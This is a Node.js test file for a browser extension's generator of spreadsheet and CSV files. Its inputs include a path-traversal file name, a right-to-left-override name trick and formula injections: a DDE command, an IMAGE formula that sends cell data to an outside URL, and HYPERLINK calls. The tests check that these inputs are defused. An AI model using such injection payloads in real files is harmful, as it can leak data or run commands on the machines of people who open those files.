// Checks the files that Claude can make in the sidebar chat. Reports (.html) need a browser and aren't covered here.
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { readFileSync } = require('node:fs');
const { join } = require('node:path');

const source = readFileSync(join(__dirname, '../firefox-extension/background/documents.js'), 'base64');
const load = import(`data:text/javascript;base64,${source}`);

// Reads a zip archive without compression from its index, the way a spreadsheet program does.
function unzip(bytes) {
  const b = Buffer.from(bytes), end = b.length - 22, files = {};
  const crc = data => { let c = 0xffffffff; for (const x of data) { c ^= x; for (let k = 0; k < 8; k++) c = c & 1 ? (c >>> 1) ^ 0xedb88320 : c >>> 1; } return (c ^ 0xffffffff) >>> 0; };
  assert.equal(b.readUInt32LE(end), 0x06054b50);
  let at = b.readUInt32LE(end + 16);
  for (let i = 0; i < b.readUInt16LE(end + 10); i++) {
    assert.equal(b.readUInt32LE(at), 0x02014b50);
    const size = b.readUInt32LE(at + 24), length = b.readUInt16LE(at + 28), start = b.readUInt32LE(at + 42), name = b.toString('utf8', at + 46, at + 46 + length);
    assert.equal(b.readUInt32LE(start), 0x04034b50);
    assert.equal(b.toString('utf8', start + 30, start + 30 + length), name);
    const data = b.subarray(start + 30 + length, start + 30 + length + size);
    assert.equal(b.readUInt32LE(at + 16), crc(data), `checksum of ${name}`);
    assert.deepEqual(b.subarray(start + 14, start + 26), b.subarray(at + 16, at + 28), 'both places say the same');
    files[name] = data.toString('utf8');
    at += 46 + length;
  }
  assert.equal(at, end);
  return files;
}
async function cells(csv) {
  const { makeFile } = await load, { bytes, odd } = makeFile('a.xlsx', csv), found = {};
  for (const [, at, style, formula, value, words] of unzip(bytes)['xl/worksheets/sheet1.xml'].matchAll(/<c r="([A-Z]+\d+)"(?: s="(\d)")?(?: t="inlineStr")?>(?:<f>([^<]*)<\/f>)?(?:<v>([^<]*)<\/v>)?(?:<is><t xml:space="preserve">([^<]*)<\/t><\/is>)?<\/c>/g)) {
    found[at] = [words ?? Number(value), ...(formula ? [formula] : []), ...(style ? [`style ${style}`] : [])];
  }
  return { found, odd };
}

test('files get safe names', async () => {
  const { makeFile } = await load, name = (n, taken) => makeFile(n, 'x', taken).name;
  assert.equal(name('../../evil.command'), 'evil.command.txt');
  assert.equal(name('C:\\temp\\run.js'), 'run.js.txt');
  assert.equal(name('photo\u202Egpj.xlsx'), 'photo gpj.xlsx');
  assert.equal(name('prices.XLS'), 'prices.xlsx');
  assert.equal(name('...'), 'file.txt');
  assert.equal(name(`${'x'.repeat(300)}.csv`).length, 84);
  assert.equal(name('a.csv', new Map([['a.csv', 1], ['a 2.csv', 1]])), 'a 3.csv');
});

test('a table becomes a spreadsheet with numbers, dates and formulas', async () => {
  const { found, odd } = await cells('Bread,Price (€),Count,Total,Baked on\nRye,5.80,2,=B2*C2,2027-01-09\n"Nut, ""big""",6.40,1,= b3 * $C$3,2027-02-31\n,,=SUM(C2:C3),=SUM(D2:D3),\n007,+41 79,-1.5,<b>&,1234567890123456\n');
  assert.deepEqual(found.B1, ['Price (€)', 'style 1']);
  assert.deepEqual([found.B2, found.C2, found.D2, found.E2], [[5.8, 'style 2'], [2], [11.6, 'B2*C2', 'style 2'], [46396, 'style 3']]);
  assert.deepEqual([found.A3, found.D3, found.E3], [['Nut, &#34;big&#34;'], [6.4, 'B3*$C$3', 'style 2'], ['2027-02-31']]);
  assert.deepEqual([found.C4, found.D4], [[3, 'SUM(C2:C3)'], [18, 'SUM(D2:D3)', 'style 2']]);
  assert.deepEqual([found.A5, found.B5, found.C5, found.D5, found.E5], [['007'], ['+41 79'], [-1.5], ['&#60;b&#62;&#38;'], ['1234567890123456']]);
  assert.deepEqual(odd, []);
});

test('formulas are worked out', async () => {
  const value = async (...lines) => (await cells(['n', 1, 2, 9, 'word', ...lines].join('\n'))).found.A6[0];
  for (const [formula, result] of Object.entries({ '=A2+A3*3': 7, '=(A2+A3)*3': 9, '=-A2-5': -6, '=A4*10%': 0.9, '=A3/A4/2': 0.111111111111111, '"=SUM(A2:A5,1)"': 13, '=AVERAGE(A2:A4)': 4, '=MIN(A2:A5)': 1, '=MAX(A2:A5)': 9, '=COUNT(A2:A5)': 3, '=COUNTA(A2:A5)': 4, '=MEDIAN(A2:A4)': 2, '=PRODUCT(A2:A4)': 18, '=Z9+1': 1 })) assert.equal(await value(formula), result, formula);
  assert.equal(await value('=A7*2', '=A2+4'), 10, 'a cell further down');
  for (const lines of [['=A6+1'], ['=A7', '=A6'], ['=A5+1'], ['=A2/0']]) assert.ok(Number.isNaN(await value(...lines)), `${lines} has no result`);
});

test('formulas that could fetch something or are broken stay text', async () => {
  const bad = ['=IMAGE("https://example.com/?"&A2)', '=HYPERLINK("https://example.com","x")', '=cmd|calc!A1', '=SUM(A1', '=5+', '=A1:A2', '=SUM()', '=='];
  const { found, odd } = await cells(['n', ...bad.map(b => `"${b.replaceAll('"', '""')}"`)].join('\n'));
  assert.deepEqual(odd, bad);
  bad.forEach((b, i) => assert.equal(found[`A${i + 2}`].length, 1, b));

  const { makeFile } = await load;
  const csv = lines => { const f = makeFile('a.csv', lines.join('\n')); return [Buffer.from(f.bytes).toString('utf8').slice(1).trimEnd().split('\r\n'), f.odd.length]; };
  assert.deepEqual(csv(['"=IMAGE(""https://example.com/?""&A2)",x', '+cmd|calc!A1', '@SUM(A1)', '"-2+HYPERLINK (""https://example.com"")"']),
    [['"\'=IMAGE(""https://example.com/?""&A2)",x', "'+cmd|calc!A1", "'@SUM(A1)", '"\'-2+HYPERLINK (""https://example.com"")"'], 4]);
  assert.deepEqual(csv(['=SUM(B1:B2),-5', '+41 (0)79 123 45 67,- 2 loaves', '"a ""b"", c",é €']), [['=SUM(B1:B2),-5', '+41 (0)79 123 45 67,- 2 loaves', '"a ""b"", c",é €'], 0]);
});
